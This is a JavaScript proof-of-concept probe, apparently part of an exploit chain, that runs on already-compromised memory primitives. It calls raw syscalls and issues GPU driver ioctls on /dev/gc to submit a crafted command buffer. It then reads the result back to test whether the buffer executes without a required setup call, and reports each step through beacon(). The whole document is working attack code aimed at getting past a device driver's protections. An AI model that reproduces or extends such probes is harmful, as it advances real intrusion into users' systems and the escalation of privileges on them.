// probe487 — does the user IB execute in vmid0 without the SET?
// Place a 5-dword WRITE_DATA IB (0xCAFEBABE -> 0xf800146000) at 0xf800145000,
// submit it via 0xc0108102 with NO SET, sleep, then read back with a frame COPY.
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133, SUBMIT = 0xc0108102;
const IB_LO = 0x00145000, IB_HI = 0x000000f8;
const TGT_LO = 0x00146000, TGT_HI = 0x000000f8;
const IB = [0xc0033700, 0x00000200, TGT_LO, TGT_HI, 0xCAFEBABE];
let P = 0, F = 0, C = 0, ro = 0, ts = 0, fd = -1, submitBuf = 0, ibRec = 0;
let val = -1, subRet = -2, subErr = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function writeframe(value, lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copytc(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16); ts = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  write64(ts, 0n); write64(ts + 8, 50000000n);
  submitBuf = malloc(0x10); write32(submitBuf + 0, 0); write32(submitBuf + 4, 1);
  ibRec = malloc(0x10);
  write32(ibRec + 0, 0xc0023f00); write32(ibRec + 4, IB_LO); write32(ibRec + 8, IB_HI); write32(ibRec + 12, 5);
  write64(submitBuf + 8, BigInt(ibRec));
  globalThis.POC_ROUNDS = 10;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R >= 1 && R <= 5) { const i = R - 1; writeframe(IB[i], IB_LO + i * 4, IB_HI); return [FR('w' + i), CL('x' + i), ER]; }
  if (R === 6) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, submitBuf], tag: 'sub' }, ER];
  if (R === 7) return [{ rax: 240, address: t.syscall_wrapper, args: [ts, 0], tag: 'sleep' }, ER];
  if (R === 8) { copytc(TGT_LO, TGT_HI); return [FR('c'), CL('xc'), ER]; }
  if (R === 9) return [RD('r'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P487O', `fd=${fd}`); return false; }
  if (R === 6) {
    subRet = n(v[1]);
    try { const ep = BigInt.asIntN(64, v[2]); if (ep > 0n) subErr = read_uint32(read_memory(Number(ep), 4, 'P487E'), 0); } catch (e) {}
    beacon('P487S', `sub=${subRet}/e${subErr}`);
    return false;
  }
  if (R === 9) { val = oracle(); beacon('P487A', `val=0x${val.toString(16)}`); return false; }
  if (R === 10) { beacon('P487', `val=0x${val.toString(16)}|sub=${subRet}/e${subErr}|ok=${val === 0xCAFEBABE ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
